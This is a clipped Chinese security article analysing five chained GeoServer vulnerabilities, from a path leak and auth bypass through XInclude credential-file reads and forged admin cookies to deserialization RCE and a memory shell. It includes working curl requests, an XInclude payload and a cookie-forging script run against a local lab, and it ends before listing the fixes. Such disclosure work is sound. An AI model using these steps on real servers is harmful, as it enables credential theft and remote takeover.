---
title: 【微信】GeoServer 从预认证 RCE 到哥斯拉内存马
source: https://mp.weixin.qq.com/s/oxBAl8mNyZOeCvEDNNLNJA
source_host: mp.weixin.qq.com
clip_date: 2026-12-03T10:26:41+08:00
trace_id: e399b2d4-3c04-4a41-9623-ccce5546724a
content_hash: 009202bc141d04c78c431719cc9e6a2e635358ffc29fa85478dfde7f9d390ab0
status: synced
tags:
  - 微信
  - 漏洞分析
  - Java安全
series: null
feed_source: 公众号聚合·Doonsec
ai_summary: GeoServer 的五个默认配置漏洞可被串联利用：匿名泄露目录、绕过鉴权、读取密钥并伪造 Cookie，最终通过 HSQLDB 反序列化实现预认证 RCE 并植入内存马。
ai_summary_style: key-points
images_status:
  total: 30
  succeeded: 30
  failed_urls: []
notion_page_id: 42b75244-d011-8176-a5df-e28f10e88a1a
ioc:
  cves:
    - CVE-2026-120705
    - CVE-2026-129242
    - CVE-2026-129243
    - CVE-2026-129244
    - CVE-2026-129245
  cwes: []
  hashes:
    - 2b513c6ab7ee36ff82a3767d76c8f957740191d6
    - 64d16ce80cfb9d0170301dc9ec6b5471c1564d07
    - b4a4f6932e66313bec2b38b84f660e0de2cf32b9
    - be516f34d0934caa001fae5aaae57efd170a8899
    - d258612eb5dd59a8eca0c141e9832f5753be7cdb
    - e5a79f69fc6d3375fc562ca89799a01796b58e9c
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> GeoServer 的五个默认配置漏洞可被串联利用：匿名泄露目录、绕过鉴权、读取密钥并伪造 Cookie，最终通过 HSQLDB 反序列化实现预认证 RCE 并植入内存马。
> 
> - **影响范围：** 受影响版本为 `<=2.27.6`、`2.28.0~2.28.5`、`3.0.0~3.0.1`；修复版为 2.27.7、2.28.6、3.0.2。利用只需要 WFS 与 REST 端点网络可达，且默认 `admin` 启用。
> - **入口链：** 使用 4092 字符的 `storedQuery_id` 触发 `File name too long`，异常的 cause 链会把 `/opt/geoserver_data` 路径回显到公开响应里，为 XInclude 读取绝对路径文件提供条件。
> - **鉴权绕过：** 当 `service=x/WFS` 时，Dispatcher 只修改局部变量来定位 WFS 服务，Request 中仍保留 `x/WFS`，导致安全规则匹配失败，匿名用户可以执行 `CreateStoredQuery` 和 `DropStoredQuery`。
> - **凭据窃取与伪造：** 查询文本在写入磁盘时会被二次解析成活 XInclude；`DescribeStoredQueries` 重新读取该文件时，可以读出 `config.xml` 和 `users.xml`。利用 remember-me 密钥与密码摘要，可在本地算出 `admin@default` 的签名 Cookie，无需密码进入后台。
> - **RCE 与驻留：** 获取管理员权限后，通过 REST 上传 HSQLDB 文件并注册 JDBC 用户服务；`getObject()` 会对 `OTHER` 列执行未使用过滤器的反序列化，从而触发 gadget。先实现一次性命令执行，再衔接哥斯拉内存马。临时缓解包括在反向代理层拒绝 `service` 含 `/`、移除 rememberme，并排查异常存储查询与 JDBC 服务。

**SecurityPaper** *2026年12月1日 17:37*

本文首发于先知社区： https://xz.aliyun.com/news/93520 \[40\] GeoServer 是开源地理空间数据服务器，基于 Java 实现，用于发布 WMS、WFS（Web 要素服务，供业务系统按范围与属性查询矢量数据）、WCS 等 OGC 标准服务，承载政务、测绘、自然资源及行业 GIS 平台的图层与空间数据。

## 一、漏洞说明

| 漏洞节 | 根因  | CVSS | Advisory | CVE |
| --- | --- | --- | --- | --- |
| 超长存储查询 ID 泄露数据目录路径 | 文件系统报错链被 OWS 异常构建器整条拼进公开响应 | 6.9（中危） | GHSA-4v26-c537-jvxc | CVE-2026-129244 |
| `service=x/WFS`<br><br>绕过服务安全规则 | Dispatcher 剥掉 `x/` 找到真服务执行，安检回调读到的却仍是 `x/WFS` | 8.8（高危） | GHSA-rv5g-g2r9-58rj | CVE-2026-129243 |
| 存储查询 XInclude 任意本地文件读 | 转义文本落盘时被二次解析成活的 `xi:include` ，重载解析器 XInclude 开启且 resolver 为 null | 8.6（高危，CVSS 3.1） | GHSA-39mw-5chv-jh47 | CVE-2026-120705 |
| remember-me 密钥可预测 |     | 9.2（严重） | GHSA-hgm3-wq4h-8vvq | CVE-2026-129245 |
| JDBC 用户服务反序列化 | 用户属性用 `getObject()` 读取，HSQLDB `OTHER` 列字节被无过滤反序列化 | 8.6（高危） | GHSA-9wf2-fcgq-vxhq | CVE-2026-129242 |

五个洞都是"默认安装即可触发"：不需要扩展插件，不需要改配置，也不需要知道管理员密码。链路成立的前提是默认 `admin` 账号处于启用状态。

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/98dc2d3f3ffbd977.png)

## 二、基本信息

| 公开时间 | 2026-11-23 |
| --- | --- |
| 编号  | CVE-2026-129242 / -129243 / -129244 / -129245 / -120705 |
| 威胁类型 | 预认证远程代码执行 |
| 利用条件 | 网络可达 WFS 与 REST 端点；默认 `admin` 启用 |

## 三、受影响版本

• `<= 2.27.6`

• `2.28.0 ~ 2.28.5`

• `3.0.0 ~ 3.0.1`

修复版本：2.27.7、2.28.6、3.0.2。

## 四、影响组件

GeoServer 是 OSGeo 旗下用得最广的开源地理空间数据服务器，基于 GeoTools + Spring 实现，按 OGC 标准（WMS/WFS/WCS/WMTS）发布地图与矢量数据，大量出现在 GIS 平台、测绘、自然资源、气象和政企内网的对外服务里。它的数据目录不仅放图层配置，还放整套安全配置： `security/config.xml` 里存 remember-me 签名密钥， `security/usergroup/default/users.xml` 里存用户密码摘要——这条链的中间两个漏洞读的正是这两个文件。默认发行版还捆绑了 HSQLDB 驱动和 DBCP 连接池，给最后一个漏洞的反序列化提供了现成 sink；而它跑在 Tomcat 11 / OpenJDK 21 上，也让后半程的内存马落地绕不开当代 JDK 的模块系统。

## 五、利用条件

1.目标 GeoServer 的 WFS 端点（ `/geoserver/wfs` ）和 REST API 网络可达；

2.数据目录里 `default` 用户组的 `admin` 账号处于启用状态（默认安装满足）；

## 六、环境搭建

### 1、环境拓扑

```latex
Windows 11 宿主机 (Docker 29.9.3)
 ├─ gs300      geoserver:3.0.0  → 127.0.0.1:18080/geoserver   漏洞版（复现用）
 ├─ gs302      geoserver:3.0.2  → 127.0.0.1:18081/geoserver   修复版（对照用）
 └─ gs300dbg   geoserver:3.0.0  → 127.0.0.1:18082/geoserver + JDWP *:5005（断点用）
```

镜像均为官方 `docker.osgeo.org/geoserver` 。3.0.0 内部是 OpenJDK 21.0.11 + Tomcat 11.0.22，数据目录 `/opt/geoserver_data/` ，context 为 `/geoserver` 。

### 2、起容器

```bash
docker pull docker.osgeo.org/geoserver:3.0.0
docker pull docker.osgeo.org/geoserver:3.0.2

docker run -d --name gs300 -p 18080:8080 docker.osgeo.org/geoserver:3.0.0
docker run -d --name gs302  -p 18081:8080 docker.osgeo.org/geoserver:3.0.2
```

调试容器在 `EXTRA_JAVA_OPTS` 里注入 JDWP agent，其余环境完全一致：

```bash
docker run -d --name gs300dbg -p 18082:8080 -p 5005:5005 \
  -e EXTRA_JAVA_OPTS="-agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=*:5005" \
  docker.osgeo.org/geoserver:3.0.0
```

### 3、调试器与基线

等 Web 界面就绪（返回 302、跳到登录页即正常）：

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:18080/geoserver/web/
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ad62bbae5758fa62.png)

jdb 直接用容器里的 JDK（ `/opt/java/openjdk/bin/jdb` ），通过 `docker exec -i` attach 同容器的 5005 端口。

基线一，匿名查询一个不存在的存储查询：

```bash
curl -s -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data "<?xml version=\"1.0\"?><wfs:GetFeature service=\"WFS\" version=\"2.0.0\" xmlns:wfs=\"http://www.opengis.net/wfs/2.0\"><wfs:StoredQuery id=\"no-such-query\"/></wfs:GetFeature>"
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4b0487eb0b6d4fbc.png)

看到 `ows:ExceptionReport` ，内容是 `No such stored query: no_such_query` ，不含任何文件路径。

基线二，匿名创建存储查询：

```bash
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://localhost:18080/geoserver/wfs \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?><wfs:CreateStoredQuery service="WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0"><wfs:StoredQueryDefinition id="probe1"><wfs:QueryExpressionText returnFeatureTypes="" language="urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression" isPrivate="false"><wfs:Query typeNames="">test</wfs:Query></wfs:QueryExpressionText></wfs:StoredQueryDefinition></wfs:CreateStoredQuery>'
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2b168e0976ba957f.png)

返回 401—— `services.properties` 里 `wfs.CreateStoredQuery=ADMIN,GROUP_ADMIN` 这条规则在正常工作，它就是漏洞二要绕过的对象。

## 七、漏洞分析

以下源码取自 https://github.com/geoserver/geoserver/tree/3.0.0，GeoTools \[1\] 部分取自 tag `35.0` 。

### 1、漏洞一：超长存储查询 ID 把数据目录顶出来（CVE-2026-129244）

**代码位置**：

•抛异常的 `getType()` ：https://github.com/geoserver/geoserver/blob/3.0.0/src/platform/src/main/java/org/geoserver/platform/resource/FileSystemResourceStore.java#L416-L432 \[2\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4c0cc96ec9dd831b.png)

WFS 存储查询（stored query）是具名保存的查询，GeoServer 把名字映射成数据目录下的文件。名字进文件系统前唯一的处理是 `toFilename()` ——只删非常规字符再拼 `.xml` ， **没有长度限制**。4092 个 `A` 拼上目录前缀就超过 Linux 单路径 4096 上限， `Files.readAttributes()` 抛 `File name too long` 。问题在 `gs-platform` 的 `FileSystemResourceStore.java` 怎么处理这个 IO 错误：

```java
@Override
public Type getType() {
    try {
        BasicFileAttributes attributes =
                java.nio.file.Files.readAttributes(file.toPath(), BasicFileAttributes.class);
        ...
    } catch (NoSuchFileException e) {
        return Type.UNDEFINED;
    } catch (IOException e) {
        throw new IllegalStateException(e);      // 把带路径的 IOException 原样包着往上抛
    }
}
```

`IllegalStateException` 一路冒到 `getStoredQuery()` 的 catch， `StoredQueryProvider.java:192` 把 `e` 挂在 `RuntimeException` 后面。最后 `gs-ows` 的 `Ows11Util` 构建 OWS 异常响应时用 `OwsUtils.dumpExceptionMessages(exception, sb, true)` 递归收集整条 cause 链的消息——文件系统异常的 message 带着完整路径，直接进了公开响应体。掐掉已知的 `/wfs/query/<id>.xml` 后缀就是数据目录。

单独看这个漏洞只是信息泄露，但它是后面 XInclude 读绝对路径文件的前置： `xi:include href` 需要绝对路径。

•包 `RuntimeException` 的 `getStoredQuery()` 与无长度限制的 `toFilename()` https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java#L177-L193 \[3\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/62cf45aa877b495d.png)

•把 cause 链拼进响应的 `Ows11Util` 与 `OwsUtils.dumpExceptionMessages`

https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/util/OwsUtils.java \[4\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/11c76ef7c2eb004b.png)

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0c0f063b46706560.png)

### 2、漏洞二：x/WFS 一个名字两种读法（CVE-2026-129243）

**代码位置**：

•剥斜杠的 `Dispatcher.findService()` 与不回写服务名的 `service()` ：

https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/Dispatcher.java#L1258-L1267 \[5\]

规则按"服务名.方法名"匹配，这里要求服务名等于 `wfs` 。而 `gs-ows` 的 `Dispatcher.findService()` 对带斜杠的服务标识有个历史逻辑——斜杠前缀被当作 workspace 上下文剥掉：

```java
1258:    Service findService(String id, String ver, String namespace) throws ServiceException {
1265:        if (id.contains("/")) {
1266:            id = id.substring(id.indexOf("/") + 1);
1267:        }
```

注意 1266 行改的只是 **局部变量** `id` ，用于查找真实服务 bean。查到后回到 `service()` 方法，674 行只把服务描述符挂到请求上， **没有回写规范化的服务名**。于是安检回调读到的 `request.getService()` 还是 `x/WFS` ，没有任何规则能匹配 `x/WFS` ，角色检查整个跳过。

jdb 断点命中 `OperationSecurityCallback.java:48` 时，匿名 `CreateStoredQuery` 请求的现场值：

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/89a0f3e4588b2265.png)

同一个请求换成 `service=WFS` 再打一遍，同一断点处 `request.service = "WFS"` 。两个请求都到了 WFS 引擎（栈一样），差别只在安检读到的名字：前者 HTTP 200 存储成功，后者 401。

•规则匹配的 `OperationSecurityCallback.operationDispatched()` ：

https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/OperationSecurityCallback.java#L47-L64 \[6\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bf8a27045e13bfd1.png)

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2811115822d86b1c.png)

•被绕过的规则表：运行时文件 `/opt/geoserver_data/security/services.properties:9-10` ，仓库里的模板在https://github.com/geoserver/geoserver/blob/3.0.0/data/release/security/services.properties \[7\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/939a8b775eebe6d6.png)

出厂的 `services.properties` 只把存储查询的写操作给了管理员：

```properties
wfs.DropStoredQuery=ADMIN,GROUP_ADMIN
wfs.CreateStoredQuery=ADMIN,GROUP_ADMIN
```

### 3、漏洞三：转义文本落盘时变成活的 XInclude（CVE-2026-120705）

**代码位置** （GeoTools 部分取 tag `35.0` ，其余 tag `3.0.0` ）：

•把 value 当新 XML 重解析的 `QueryExpressionTextTypeBinding.encode()` ：GeoToolshttps://github.com/geotools/geotools/blob/35.0/modules/extension/xsd/xsd-wfs/src/main/java/org/geotools/wfs/v2_0/bindings/QueryExpressionTextTypeBinding.java#L87-L104 \[8\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/05acd76866dfac76.png)

有了匿名写存储查询的能力，下一个漏洞利用"查询文本"字段做文章。

```xml
<wfs:Query typeNames="">
  <xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns=""
    href="file:///opt/geoserver_data/security/config.xml" parse="text"/>
  <xi:include ... href="file:///.../users.xml" parse="xml"/>
</wfs:Query>
```

请求解析器把 `<` 解码成字符 `<` ，GeoTools 解析 WFS 时把字符数据追加进 `QueryExpressionTextType.value` ——此时它是纯文本。落盘走 `putStoredQuery()` 的 Encoder，对 `QueryExpressionTextType` 的编码绑定是 GeoTools 35.0 的 `QueryExpressionTextTypeBinding.encode()` 。104 行把 `value` 当 **新的 XML 文档** 重新 SAX 解析——字面 `<` 从这一刻起成了标记（91 行的 `!isIsPrivate()` 也是 PoC 里 `isPrivate="false"` 必须显式写的原因）。断点现场显示解码后的文本已经躺在 EMF 对象的 `value` 字段里，重解析后落盘的文件里 include 已是 **活的元素** （Encoder 序列化时把前缀改成了 `null:`，但命名空间 URI 仍是标准 XInclude，按 URI 识别不影响后续展开）。公开的 `DescribeStoredQueries` 操作会用 **新建的解析器** 重读这个文件（ `StoredQueryProvider.java:245` ），而 GeoTools 构建 SAX 工厂时 `XMLUtils` 里有一行 `factory.setXIncludeAware(!supportDTD)` ——DTD 支持关着（防 XXE）， **XInclude 因此开着**。启动早期 `GeoserverInitStartupListener` 又往 GeoTools 的进程级 hints 里装了 `NullEntityResolver` ：宣称所有协议都能解析、实际返回 null，等于让解析器自己去打开 `file:` 引用。两个安全开关在这里正好错位：XXE 被防住了，XInclude 没防。

•落盘与重读的 `putStoredQuery()` / `parseStoredQuery()` ：https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java#L216-L248 \[9\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/13aca0e575e3962b.png)

• `setXIncludeAware(!supportDTD)` 所在的 `XMLUtils` ：GeoTools

https://github.com/geotools/geotools/blob/35.0/modules/library/xml/src/main/java/org/geotools/xml/XMLUtils.java#L283-L300 \[10\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/32c8056d35edeea5.png)

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5bdad9fa11646e7b.png)

• `NullEntityResolver` （是 GeoTools 的类，不是 GeoServer 的）

https://github.com/geotools/geotools/blob/35.0/modules/library/metadata/src/main/java/org/geotools/util/NullEntityResolver.java#L34-L61 \[11\]

•安装 resolver 的 `GeoserverInitStartupListener`

https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/GeoserverInitStartupListener.java#L94-L100 \[12\]

### 4、漏洞四：不用破密码，直接签 Cookie（CVE-2026-129245）

**代码位置**：

•用户名@用户组服务名 的解析 `RememberMeUserDetailsService` ：https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/rememberme/RememberMeUserDetailsService.java#L47 \[13\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/cc4a9309ed38678b.png)

•验证签名的 `processAutoLoginCookie()` ：Spring Securityhttps://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/TokenBasedRememberMeServices.java#L139 \[14\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4274eefc52c21c6a.png)

•自动登录入口 `RememberMeAuthenticationFilter.doFilter()` ：同目录https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/RememberMeAuthenticationFilter.java#L118 \[15\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2b488bd5f259ae7b.png)

GeoServer 的 remember-me 用户名格式是 用户名@用户组服务名，默认管理员就是 `admin@default` 。Spring Security 7.0.5 的 `TokenBasedRememberMeServices` 校验签名的方式是对 `username:tokenExpiryTime:password:getKey()` 做 SHA-256—— `password` （摘要）和 `key` 都已经从漏洞三拿到，攻击者在本地就能算出合法签名，拼出 Cookie。

不带任何凭据访问管理员页面，本来会被 302 到登录表单。

给浏览器只塞这一枚伪造的 remember-me Cookie（无 JSESSIONID、无账密）再访问同一页面， `RememberMeAuthenticationFilter` 直接完成自动登录——断点栈是 `TokenBasedRememberMeServices.processAutoLoginCookie:139 ← RememberMeAuthenticationFilter.doFilter:118` ， `username = "admin@default"` ：

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8c7eea7653fb12dd.png)

### 5、漏洞五：JDBC 用户服务的 OTHER 列反序列化（CVE-2026-129242）

管理员之后路就宽了：REST 的 `PUT /rest/resource/...` 能往数据目录写文件， `POST /rest/security/usergroupservices` 能注册新的用户组服务。GeoServer 自带 HSQLDB 驱动， `JdbcSecurityConfigValidator` 又允许本地 `jdbc:hsqldb:file:` URL，所以可以把一个构造好的 HSQLDB 文件数据库传上去再注册成 JDBC 用户组服务。库里 `user_props` 表的关键在第三列类型是 `OTHER` （HSQLDB 对 Java 对象的列类型），用 `setObject()` 存进一个序列化对象图——经典的 PriorityQueue + BeanComparator(outputProperties) + Spring AOP 代理的 TemplatesImpl gadget。

反序列化的触发点在 `gs-sec-jdbc` 的 `JDBCUserGroupService.getUserByUsername()` ：

```java
171:                ps2 = getDMLStatement("userprops.selectForUser", con);
174:                while (rs2.next()) {
175:                    String propName = rs2.getString(1);
176:                    Object propValue = rs2.getObject(2);      // ← 这里
```

`getObject()` 对 HSQLDB 意味着 `JDBCResultSet.getObject()` 里 `Types.OTHER` 分支把列字节交给 `JavaObjectData.getObject()` ，后者一行 `InOutUtil.deserialize(data)` ——裸 `new ObjectInputStream(...).readObject()` ， **没有任何 filter**。

触发点 `rs2.getObject(2)` 所在的 `getUserByUsername()` ：

https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JDBCUserGroupService.java#L155-L176 \[16\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/950b92fbb17f9d19.png)

查任意库内用户的分组就会先走 `getUserByUsername` 加载属性，gadget 起爆， `defineClass` 加载攻击者 translet 并实例化，构造器里的代码随之执行。到这一步， **一次性的命令执行已经打通**——但这正是本文后半程的起点：执行完就结束，没有会话、没有驻留，gadget 抛出的序列化异常还让触发请求 500。

•放行 `jdbc:hsqldb:file:` 的 `JdbcSecurityConfigValidator` ：https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JdbcSecurityConfigValidator.java#L96-L111 \[17\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0aca6eedd44a1cf8.png)

•触发入口 `UsersRestController` （restconfig 模块）：https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/security/UsersRestController.java#L162 \[18\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/71a5a58d24fbda45.png)

•上传入口 `ResourceController` ：https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/resources/ResourceController.java#L328-L350 \[19\]

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1bdb4f6872ee47cc.png)

•HSQLDB 反序列化链（2.7.2）： `hsqldb/src/org/hsqldb/jdbc/JDBCResultSet.java` → `hsqldb/src/org/hsqldb/types/JavaObjectData.java` → `hsqldb/src/org/hsqldb/lib/InOutUtil.java` （ `hsqldb-2.7.2.jar` ）

### 6、完整调用链

```latex
漏洞二（权限绕过，CVE-2026-129243）
  POST /geoserver/wfs  service="x/WFS"
    -> Dispatcher.findService(            Dispatcher.java:1265   剥掉 "x/"，按 "WFS" 找到服务（只改局部变量）
    -> Dispatcher.service(                Dispatcher.java:674    只挂 serviceDescriptor，Request.service 仍是 "x/WFS"
    -> OperationSecurityCallback.operationDispatched(   OperationSecurityCallback.java:48
    -> 规则循环 :57-:64                    "wfs" != "x/WFS" → bestMatch=null → 角色检查跳过

漏洞三（XInclude 文件读，CVE-2026-120705）
  POST /geoserver/wfs  CreateStoredQuery（经漏洞二匿名通过）
    -> Dispatcher.execute(                Dispatcher.java:1008
    -> CreateStoredQuery.run(             CreateStoredQuery.java:52
    -> StoredQueryProvider.putStoredQuery(   StoredQueryProvider.java:227
    -> QueryExpressionTextTypeBinding.encode(  QueryExpressionTextTypeBinding.java:104
                                           重解析 value 文本 → 活的 xi:include 落盘
  GET /geoserver/wfs  DescribeStoredQueries
    -> DescribeStoredQueries.run(         DescribeStoredQueries.java:43
    -> StoredQueryProvider.getStoredQuery(   StoredQueryProvider.java:190
    -> StoredQueryProvider.parseStoredQuery(  StoredQueryProvider.java:245   新 Parser，XInclude 开、resolver 为 null

漏洞四（伪造 Cookie，CVE-2026-129245）
  GET /web/.../StatusPage  Cookie: remember-me=<伪造>
    -> RememberMeAuthenticationFilter.doFilter(   RememberMeAuthenticationFilter.java:118
    -> TokenBasedRememberMeServices.processAutoLoginCookie(  TokenBasedRememberMeServices.java:139

漏洞五（反序列化，CVE-2026-129242）
  GET /rest/security/usergroup/service/{svc}/user/PWN/groups （漏洞四的 admin 会话）
    -> UsersRestController.getGroupsFromUser(    UsersRestController.java:162
    -> JDBCUserGroupService.getUserByUsername(   JDBCUserGroupService.java:176   rs2.getObject(2)
    -> DelegatingResultSet.getObject(           DelegatingResultSet.java:325   DBCP 两层
    -> JDBCResultSet.getObject( → JavaObjectData.getObject( → InOutUtil.deserialize(
                                             裸 ObjectInputStream.readObject()，无 filter
```

## 八、漏洞复现与利用验证

### 1、五个漏洞分步复现

**漏洞一：超长 ID 泄露数据目录路径。** 匿名 POST 一个 4092 字符 `storedQuery_id` 的 GetFeature：

```bash
python -c "print('A'*4092, end='')" > longid.txt
set /p LONGID=<longid.txt
curl -s -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data "<?xml version=\"1.0\"?><wfs:GetFeature service=\"WFS\" version=\"2.0.0\" xmlns:wfs=\"http://www.opengis.net/wfs/2.0\"><wfs:StoredQuery id=\"%LONGID%\"/></wfs:GetFeature>" > stage1-out.xml
python -c "import re; t=open('stage1-out.xml',encoding='utf-8').read(); m=re.search(r'/[^ ]*/wfs/query/A+\.xml', t); print(m.group(0) if m else 'MISS')"
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/36e74e659c7bfbe3.png)

异常文本完整回显 `/opt/geoserver_data/wfs/query/AAA….xml` ，掐掉 `/wfs/query/` 后面的部分就是数据目录 `/opt/geoserver_data` ，漏洞三要用。

**漏洞二：** `x/WFS` **绕过检查。** 把基线二的请求体里 `service="WFS"` 改成 `service="x/WFS"` 重发：

```bash
curl -s -o NUL -w "%{http_code}\n" -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data "<?xml version=\"1.0\"?><wfs:CreateStoredQuery service=\"x/WFS\" version=\"2.0.0\" xmlns:wfs=\"http://www.opengis.net/wfs/2.0\"><wfs:StoredQueryDefinition id=\"probe2\"><wfs:QueryExpressionText returnFeatureTypes=\"\" language=\"urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression\" isPrivate=\"false\"><wfs:Query typeNames=\"\">test</wfs:Query></wfs:QueryExpressionText></wfs:StoredQueryDefinition></wfs:CreateStoredQuery>"
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/73543396df986d4d.png)

`service=WFS` 401， `service=x/WFS` 200 存储成功。用完删掉：

```bash
curl -s "http://localhost:18080/geoserver/wfs?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id=probe2" -o NUL
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/cd4accd7a3742d6c.png)

**漏洞三：XInclude 读密钥与摘要。** 把下面的 XML 存成 `chain3.xml` ：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<wfs:CreateStoredQuery service="x/WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0">
 <wfs:StoredQueryDefinition id="mem-step3">
  <wfs:QueryExpressionText returnFeatureTypes="" language="urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression" isPrivate="false">
   <wfs:Query typeNames=""><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns="" href="file:///opt/geoserver_data/security/config.xml" parse="text"/><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns="" href="file:///opt/geoserver_data/security/usergroup/default/users.xml" parse="xml"/></wfs:Query>
  </wfs:QueryExpressionText>
</wfs:StoredQueryDefinition>
</wfs:CreateStoredQuery>
curl -s -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data @chain3.xml -o NUL -w "%{http_code}\n"
curl -s "http://localhost:18080/geoserver/wfs?service=WFS&version=2.0.0&request=DescribeStoredQueries&storedQuery_id=mem-step3" -o chain3-out.xml
python -c "import re; t=open('chain3-out.xml',encoding='utf-8').read(); m=re.search(r'<wfs:key>([^<]*)</wfs:key>', t); print(m.group(0) if m else 'MISS'); m=re.search(r'digest1:[0-9a-zA-Z+/=]+', t); print(m.group(0) if m else 'MISS')"
curl -s "http://localhost:18080/geoserver/wfs?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id=mem-step3" -o NUL
```

digest 必须完整复制，只粘前半截会导致漏洞四签名对不上。

**漏洞四：伪造 remember-me Cookie。** 存成 `forge.py` ，把漏洞三拿到的 key 和完整 digest 填进去：

```python
import base64, hashlib, time, urllib.parse
KEY = "geoserver"                  
VERIFIER = "digest1:D9miJH/hVgfxZJscMafEtbtliG0ROxhLfsznyWfG38X2pda2JOSV4POi55PQI4tw"
username, expiry = "admin@default", int(time.time()*1000) + 3_600_000
sig = hashlib.sha256(f"{username}:{expiry}:{VERIFIER}:{KEY}".encode()).hexdigest()
fields = (username, str(expiry), "SHA256", sig)
token = base64.b64encode(":".join(urllib.parse.quote_plus(v, safe="*.-_") for v in fields).encode()).decode().rstrip("=")
print(f"remember-me={token}")
python forge.py > token.txt
set /p TOKEN=<token.txt
curl -s -D - -o NUL "http://localhost:18080/geoserver/web/wicket/bookmarkable/org.geoserver.web.admin.StatusPage" -H "Cookie: %TOKEN%" | findstr /i "HTTP/ Location Set-Cookie"
```

`<token>` 是 forge.py 打印的值。不带 Cookie 时同一地址是 302 到登录页；带伪造 Cookie 后应看到 200， `Set-Cookie` 下发 admin 的 JSESSIONID， `/rest/security/usergroupservices` 返回 200。

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d0ec7397e478e967.png)

**漏洞五：反序列化命令执行。**

REST 上传 `payload.properties` / `payload.script` （内嵌命令执行 translet 的 HSQLDB 库）→ 注册 JDBC 用户组服务 → 请求 `/rest/security/usergroup/service/jdbc_geoserver_poc/user/PWN/groups` 触发：

HTTP 500 正是 gadget 执行后的序列化异常，命令输出由 translet 写进 `result.txt` 再经 REST 读回。

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9137f71b78b45a33.png)

**连接内存马**

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/db712341212aaae1.png)

## 九、修复措施

### 1、安全更新

升级到 **2.27.7 / 2.28.6 / 3.0.2** （镜像 `docker.osgeo.org/geoserver:<tag>` ）。五个修复分别是：

